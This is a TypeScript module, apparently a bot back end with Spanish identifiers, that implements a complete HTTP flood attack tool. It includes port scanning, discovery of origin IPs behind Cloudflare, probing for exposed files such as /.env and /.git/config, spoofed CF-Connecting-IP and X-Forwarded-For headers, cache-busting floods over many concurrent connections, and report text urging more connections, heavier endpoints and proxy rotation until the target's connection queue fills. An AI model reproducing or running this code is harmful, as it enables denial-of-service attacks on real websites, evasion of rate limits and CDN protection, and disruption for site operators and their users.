import net from 'node:net';
import { promises as dns } from 'node:dns';
import { URL } from 'node:url';
import { Agent as HttpsAgent, request as httpsReq } from 'node:https';
import { Agent as HttpAgent, request as httpReq } from 'node:http';

export const PUERTOS = [80, 443, 8080, 8443, 3000, 5000, 8000, 8888,
    2083, 2087, 3306, 22, 21, 5432, 6379, 27017, 9200, 25565];

const UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1',
    'curl/8.5.0',
];

const RUTAS_RECON = ['/', '/api', '/api/catalog', '/graphql', '/login', '/admin',
    '/robots.txt', '/sitemap.xml', '/.env', '/.git/config', '/server-status',
    '/health', '/status', '/metrics', '/docs', '/swagger.json'];

export interface Objetivo { host: string; puerto: number; tls: boolean; ruta: string; }

export interface Vector {
    id: string; host: string; puerto: number; tls: boolean; ruta: string;
    cab: 'normal' | 'cf' | 'xff'; nota: string;
}

export interface Stats {
    total: number; ok: number; bad: number; r429: number; err: number;
    to: number; ref: number; otro: number; inicio: number;
}

export interface Stat { total: number; ok: number; mal: number; err: number; }

export const statsVacias = (): Stats => ({
    total: 0, ok: 0, bad: 0, r429: 0, err: 0, to: 0, ref: 0, otro: 0, inicio: Date.now(),
});

const ipFalsa = () =>
    `${1 + Math.floor(Math.random() * 223)}.${Math.floor(Math.random() * 256)}.${Math.floor(Math.random() * 256)}.${1 + Math.floor(Math.random() * 254)}`;

const esperar = (ms: number) => new Promise((r) => setTimeout(r, ms));

export function normalizar(entrada: string): Objetivo | null {
    try {
        const conEsquema = /^https?:\/\//i.test(entrada) ? entrada : `https://${entrada}`;
        const u = new URL(conEsquema);
        if (!u.hostname) return null;
        const tls = u.protocol === 'https:';
        return {
            host: u.hostname,
            puerto: Number(u.port) || (tls ? 443 : 80),
            tls,
            ruta: u.pathname && u.pathname !== '/' ? u.pathname : '/',
        };
    } catch {
        return null;
    }
}

// ---------- escaneo ----------
export function escanear(host: string, puertos: number[] = PUERTOS, timeout = 1500, conc = 100): Promise<number[]> {
    return new Promise((resolve) => {
        const abiertos: number[] = [];
        let i = 0, activos = 0, terminados = 0;
        if (!puertos.length) return resolve([]);

        const siguiente = () => {
            while (activos < conc && i < puertos.length) {
                const puerto = puertos[i++];
                activos++;
                const s = net.connect({ host, port: puerto });
                let hecho = false;
                const cerrar = (ok: boolean) => {
                    if (hecho) return;
                    hecho = true;
                    activos--; terminados++;
                    s.destroy();
                    if (ok) abiertos.push(puerto);
                    if (terminados === puertos.length) resolve(abiertos.sort((a, b) => a - b));
                    else siguiente();
                };
                s.setTimeout(timeout, () => cerrar(false));
                s.once('connect', () => cerrar(true));
                s.once('error', () => cerrar(false));
            }
        };
        siguiente();
    });
}

export function huella(host: string, puerto: number): Promise<{ puerto: number; server: string; title: string; tipo: string }> {
    return new Promise((resolve) => {
        const dato = { puerto, server: '', title: '', tipo: '?' };
        const tls = puerto === 443 || puerto === 8443 || puerto === 2083 || puerto === 2087;
        const req = (tls ? httpsReq : httpReq)({
            host, port: puerto, path: '/', method: 'GET', timeout: 4000,
            rejectUnauthorized: false, servername: host,
            headers: { 'User-Agent': UAS[3], Connection: 'close' },
        }, (res) => {
            let cuerpo = '';
            dato.server = String(res.headers.server || '');
            res.setEncoding('utf8');
            res.on('data', (c) => { if (cuerpo.length < 4096) cuerpo += c; });
            res.on('end', () => {
                const t = /<title>([^<]{1,60})<\/title>/i.exec(cuerpo);
                if (t) dato.title = t[1].trim();
                const s = dato.server.toLowerCase();
                if (s.includes('cloudflare')) dato.tipo = 'cloudflare';
                else if (s.includes('nginx') || s.includes('apache') || s.includes('litespeed')) dato.tipo = 'web';
                else if (s.includes('openssh')) dato.tipo = 'ssh';
                resolve(dato);
            });
        });
        req.on('timeout', () => { req.destroy(); resolve(dato); });
        req.on('error', () => resolve(dato));
        req.end();
    });
}

// ---------- cabeceras ----------
export function cabDe(modo: string, host: string): Record<string, string> {
    const ip = ipFalsa();
    const h: Record<string, string> = {
        Host: host,
        'User-Agent': UAS[Math.floor(Math.random() * UAS.length)],
        Accept: '*/*',
        'Accept-Encoding': 'identity',
        'Cache-Control': 'no-cache',
        Referer: `https://${host}/`,
    };
    if (modo === 'cf') {
        h['CF-Connecting-IP'] = ip;
        h['CF-Ray'] = `${Math.random().toString(16).slice(2, 18)}-IAD`;
        h['CF-IPCountry'] = 'MX';
    }
    if (modo === 'xff') {
        h['X-Forwarded-For'] = ip;
        h['X-Real-IP'] = ip;
        h['X-Forwarded-Proto'] = 'https';
    }
    return h;
}

function cabeceras(host: string): Record<string, string> {
    return { ...cabDe('xff', host), Connection: 'keep-alive' };
}

export function pedir(o: { host: string; puerto: number; tls: boolean; ruta: string; cab: string; timeout?: number }):
    Promise<{ code: number; server: string; cuerpo: string }> {
    return new Promise((res) => {
        const r = (o.tls ? httpsReq : httpReq)({
            host: o.host, port: o.puerto, path: o.ruta, method: 'GET',
            timeout: o.timeout || 6000, rejectUnauthorized: false, servername: o.host,
            headers: cabDe(o.cab, o.host),
        }, (resp) => {
            let c = '';
            resp.setEncoding('utf8');
            resp.on('data', (d) => { if (c.length < 60000) c += d; });
            resp.on('end', () => res({ code: resp.statusCode || 0, server: String(resp.headers.server || ''), cuerpo: c }));
        });
        r.on('timeout', () => { r.destroy(); res({ code: 0, server: '', cuerpo: '' }); });
        r.on('error', () => res({ code: 0, server: '', cuerpo: '' }));
        r.end();
    });
}

async function caminosDe(host: string, puerto: number, tls: boolean): Promise<string[]> {
    const set = new Set<string>(RUTAS_RECON);
    for (const ruta of ['/robots.txt', '/sitemap.xml', '/']) {
        const { cuerpo } = await pedir({ host, puerto, tls, ruta, cab: 'normal' });
        for (const m of cuerpo.matchAll(/(?:href|loc|Disallow|Allow)[=:]\s*"?(\/[^"'\s>]{1,60})/gi)) set.add(m[1]);
    }
    return [...set].slice(0, 40);
}

// ---------- reconocimiento ----------
export async function reconocer(dominio: string): Promise<{ vectores: Vector[]; informe: string[] }> {
    const informe: string[] = [];
    let ips: string[] = [];
    try { ips = await dns.resolve4(dominio); } catch { informe.push('⚠️ sin DNS'); }

    const abiertos: number[] = [];
    for (const ip of ips.slice(0, 2)) abiertos.push(...(await escanear(ip, PUERTOS)));
    informe.push(`🔓 puertos: ${abiertos.length ? abiertos.join(', ') : 'ninguno'}`);

    const origenes: string[] = [];
    for (const ip of ips.slice(0, 2)) {
        for (const p of [80, 443].filter((x) => abiertos.includes(x))) {
            const h = await huella(ip, p);
            if (h.tipo === 'cloudflare') continue;
            const probe = await pedir({ host: ip, puerto: p, tls: p === 443, ruta: '/', cab: 'normal' });
            if (probe.code && probe.code !== 403) {
                origenes.push(`${ip}:${p}`);
                informe.push(`✅ origen directo ${ip}:${p}`);
            } else if (probe.code === 403) {
                informe.push(`⛔ origen ${ip}:${p} filtrado`);
            }
        }
    }

    const [oh, op] = (origenes[0] || `${dominio}:443`).split(':');
    const base = { host: oh, puerto: Number(op), tls: Number(op) === 443 };

    const buenos: string[] = [];
    for (const ruta of await caminosDe(base.host, base.puerto, base.tls)) {
        const p = await pedir({ ...base, ruta, cab: 'normal', timeout: 4000 });
        if (p.code && p.code < 400) buenos.push(ruta);
    }
    informe.push(`🔎 ${buenos.length} rutas útiles`);

    const vectores: Vector[] = [];
    const modos: ('normal' | 'cf' | 'xff')[] = origenes.length ? ['normal', 'xff'] : ['cf', 'xff', 'normal'];
    let n = 0;
    for (const ruta of buenos.slice(0, 6)) {
        for (const modo of modos) {
            if (vectores.length >= 12) break;
            vectores.push({
                id: `v${++n}`, host: base.host, puerto: base.puerto, tls: base.tls,
                ruta, cab: modo, nota: `${origenes.length ? 'origen' : 'dominio'}·${modo}·${ruta}`,
            });
        }
    }
    if (origenes.length && abiertos.includes(80)) {
        vectores.push({ id: `v${++n}`, host: oh, puerto: 80, tls: false, ruta: '/', cab: 'xff', nota: 'origen·:80' });
    }
    if (!vectores.length) informe.push('❌ sin vectores viables');
    return { vectores, informe };
}

// ---------- flood simple (un solo objetivo) ----------
export async function flood(o: Objetivo, opciones: {
    conns: number; duracionMs: number; timeout?: number;
    stats?: Stats; signal?: AbortSignal; onTick?: (s: Stats) => void;
}): Promise<Stats> {
    const stats = opciones.stats || statsVacias();
    const timeout = opciones.timeout ?? 10000;
    const fin = Date.now() + opciones.duracionMs;
    const agente = o.tls
        ? new HttpsAgent({ keepAlive: true, maxSockets: opciones.conns, rejectUnauthorized: false })
        : new HttpAgent({ keepAlive: true, maxSockets: opciones.conns });

    const peticion = () => new Promise<void>((resolve) => {
        let cerrado = false;
        const cerrar = () => { if (!cerrado) { cerrado = true; resolve(); } };
        const ruta = `${o.ruta}${o.ruta.includes('?') ? '&' : '?'}_=${Math.random().toString(36).slice(2)}`;

        const req = (o.tls ? httpsReq : httpReq)({
            host: o.host, port: o.puerto, path: ruta, method: 'GET',
            headers: cabeceras(o.host), agent: agente, timeout,
            servername: o.host, rejectUnauthorized: false,
        }, (res) => {
            const code = res.statusCode || 0;
            stats.total++;
            if (code === 429) stats.r429++;
            else if (code < 400) stats.ok++;
            else stats.bad++;
            res.resume();
            res.on('end', cerrar);
            res.on('error', cerrar);
        });

        req.on('timeout', () => { stats.total++; stats.err++; stats.to++; req.destroy(); cerrar(); });
        req.on('error', (e: any) => {
            stats.total++; stats.err++;
            if (e?.code === 'ECONNREFUSED') stats.ref++; else stats.otro++;
            cerrar();
        });
        req.end();
    });

    const obrero = async () => {
        while (Date.now() < fin && !opciones.signal?.aborted) await peticion();
    };

    const tareas: Promise<void>[] = [];
    for (let i = 0; i < opciones.conns; i++) tareas.push(obrero());

    while (Date.now() < fin && !opciones.signal?.aborted) {
        if (opciones.onTick) opciones.onTick(stats);
        await esperar(4000);
    }
    await Promise.all(tareas);
    agente.destroy();
    return stats;
}

// ---------- ataque por vector ----------
export function atacar(v: Vector, conns: number, duracionMs: number, st: Stat, stop: { v: boolean }): Promise<void> {
    const agente = v.tls
        ? new HttpsAgent({ keepAlive: true, maxSockets: conns, rejectUnauthorized: false })
        : new HttpAgent({ keepAlive: true, maxSockets: conns });
    const fin = Date.now() + duracionMs;

    const uno = () => new Promise<void>((res) => {
        let hecho = false;
        const cerrar = () => { if (!hecho) { hecho = true; res(); } };
        const r = (v.tls ? httpsReq : httpReq)({
            host: v.host, port: v.puerto, method: 'GET',
            path: `${v.ruta}${v.ruta.includes('?') ? '&' : '?'}_=${Math.random().toString(36).slice(2)}`,
            headers: cabDe(v.cab, v.host), agent: agente, timeout: 12000,
            rejectUnauthorized: false, servername: v.host,
        }, (resp) => {
            st.total++;
            if ((resp.statusCode || 0) < 400) st.ok++; else st.mal++;
            resp.resume();
            resp.on('end', cerrar);
            resp.on('error', cerrar);
        });
        r.on('timeout', () => { st.total++; st.err++; r.destroy(); cerrar(); });
        r.on('error', () => { st.total++; st.err++; cerrar(); });
        r.end();
    });

    const obreros: Promise<void>[] = [];
    for (let i = 0; i < conns; i++) {
        obreros.push((async () => { while (Date.now() < fin && !stop.v) await uno(); })());
    }
    return Promise.all(obreros).then(() => agente.destroy());
}

// ---------- informe ----------
export function informe(s: Stats, duracionMs: number): string {
    const seg = Math.max((Date.now() - s.inicio) / 1000, 1);
    const lineas = [
        `📊 *Peticiones:* ${s.total}  (\`${(s.total / seg).toFixed(0)}/s\`)`,
        `✅ *Correctas:* ${s.ok}   ⏳ *Limitadas (429):* ${s.r429}`,
        `⚠️ *Errores:* ${s.err}   · timeout ${s.to} · refused ${s.ref} · otros ${s.otro}`,
        `🕒 *Duración:* ${Math.round(duracionMs / 1000)} s`,
    ];
    if (s.total > 0) {
        if (s.r429 / s.total > 0.5) lineas.push('🚦 El limitador manda: hace falta rotar IPs (proxies).');
        else if (s.ref / s.total > 0.15) lineas.push('🔥 Cola de conexiones llena: eso es lo que buscas.');
        else if (s.ok / s.total > 0.9) lineas.push('😴 Aguanta bien: sube conexiones o usa endpoints pesados.');
    }
    return lineas.join('\n');
}
